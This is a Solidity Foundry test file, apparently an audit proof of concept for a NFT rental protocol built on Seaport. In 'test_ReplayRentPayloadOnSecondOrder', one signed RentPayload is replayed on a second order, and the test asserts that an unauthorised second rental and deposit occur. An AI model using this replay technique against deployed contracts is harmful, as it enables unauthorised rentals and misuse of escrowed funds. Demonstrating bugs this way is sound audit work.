// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;

import "forge-std/Test.sol";

import {ZoneParameters} from "@seaport-core/lib/rental/ConsiderationStructs.sol";
import {SpentItem, ReceivedItem, ItemType as SeaportItemType} from "@seaport-types/lib/ConsiderationStructs.sol";
import {Kernel, SeaportRelay} from "@src/Kernel.sol";
import {toKeycode, toRole} from "@src/libraries/KernelUtils.sol";
import {ZoneInterface} from "@src/interfaces/IZone.sol";
import {Storage} from "@src/modules/Storage.sol";
import {PaymentEscrow} from "@src/modules/PaymentEscrow.sol";
import {Create} from "src/policies/Create.sol";
import {
    RentPayload,
    OrderFulfillment,
    OrderMetadata,
    OrderType,
    Hook
} from "@src/libraries/RentalStructs.sol";

contract RenterSafe {
    address public owner;

    constructor(address owner_) {
        owner = owner_;
    }

    function isOwner(address who) external view returns (bool) {
        return who == owner;
    }
}

contract RentPayloadReplayTest is Test {
    Kernel kernel;
    Storage store;
    PaymentEscrow escrow;
    Create create;
    SeaportRelay seaport;
    RenterSafe safe;

    uint256 signerPk = 0xA11CE;
    address protocolSigner;
    address lender = address(0x1E17D);
    address renter = address(0xBEEF);
    address nft = address(0x721);
    address token = address(0x20);

    bytes32 constant ORDER_A = keccak256("seaport order A");
    bytes32 constant ORDER_B = keccak256("seaport order B");

    function setUp() public {
        protocolSigner = vm.addr(signerPk);
        kernel = new Kernel();
        store = new Storage();
        escrow = new PaymentEscrow();
        create = new Create(kernel);
        seaport = new SeaportRelay();
        safe = new RenterSafe(renter);

        kernel.installModule(toKeycode("STORE"), address(store));
        kernel.installModule(toKeycode("ESCRW"), address(escrow));
        kernel.activatePolicy(create);
        kernel.grantRole(toRole("SEAPORT"), address(seaport));
        kernel.grantRole(toRole("CREATE_SIGNER"), protocolSigner);

        store.setCreatePolicy(address(create));
        escrow.setCreatePolicy(address(create));
        store.setSafe(address(safe));
        store.setWhitelist(nft, token);
    }

    function _metadata() internal pure returns (OrderMetadata memory m) {
        m.orderType = OrderType.BASE;
        m.rentDuration = 1 days;
        m.hooks = new Hook[](0);
        m.emittedExtraData = "";
    }

    // The protocol signer signs one RentPayload, for seaport order A only.
    function _signedPayloadForOrderA() internal view returns (bytes memory extraData) {
        RentPayload memory p;
        p.orderHash = ORDER_A;
        p.fulfillment = OrderFulfillment({recipient: address(safe)});
        p.metadata = _metadata();
        p.expiration = block.timestamp + 1 hours;
        p.intendedFulfiller = renter;

        bytes32 digest = keccak256(
            abi.encodePacked("\x19\x01", create.domainSeparator(), create.getRentPayloadHash(p))
        );
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(signerPk, digest);
        extraData = abi.encode(p, abi.encode(v, r, s));
    }

    function _zoneParams(bytes32 orderHash, uint256 nftId, bytes memory extraData)
        internal
        view
        returns (ZoneParameters memory zp)
    {
        zp.orderHash = orderHash;
        zp.fulfiller = renter;
        zp.offerer = lender;
        zp.offer = new SpentItem[](1);
        zp.offer[0] = SpentItem(SeaportItemType.ERC721, nft, nftId, 1);
        zp.consideration = new ReceivedItem[](1);
        zp.consideration[0] = ReceivedItem(SeaportItemType.ERC20, token, 0, 100, payable(address(escrow)));
        zp.totalExecutions = new ReceivedItem[](2);
        zp.totalExecutions[0] = ReceivedItem(SeaportItemType.ERC721, nft, nftId, 1, payable(address(safe)));
        zp.totalExecutions[1] = ReceivedItem(SeaportItemType.ERC20, token, 0, 100, payable(address(escrow)));
        zp.extraData = extraData;
        zp.orderHashes = new bytes32[](0);
        zp.zoneHash = create.getOrderMetadataHash(_metadata());
    }

    /// Control: the signed payload, used once on the order it was signed for,
    /// starts exactly one rental and credits one payment to the escrow.
    function test_SignedPayloadStartsOneRental() public {
        bytes memory extraData = _signedPayloadForOrderA();
        seaport.fulfill(ZoneInterface(address(create)), _zoneParams(ORDER_A, 1, extraData));

        assertEq(store.totalRentals(), 1, "one rental stored");
        assertEq(escrow.balanceOf(token), 100, "one payment credited");
    }

    /// Proof: the same signed RentPayload (signed for seaport order A) is
    /// replayed on a different seaport order B and Create accepts it again,
    /// starting a second rental the protocol signer never authorised.
    function test_ReplayRentPayloadOnSecondOrder() public {
        bytes memory extraData = _signedPayloadForOrderA();

        seaport.fulfill(ZoneInterface(address(create)), _zoneParams(ORDER_A, 1, extraData));
        assertEq(store.totalRentals(), 1);

        // Replay the identical extraData (payload + signature) on order B.
        seaport.queue(ZoneInterface(address(create)), _zoneParams(ORDER_B, 2, extraData));
        payable(address(seaport)).call{value: 0}("");

        uint256 rentals = store.totalRentals();
        uint256 deposits = escrow.balanceOf(token);
        assertEq(rentals, 2);
        assertEq(deposits, 200);
    }
}
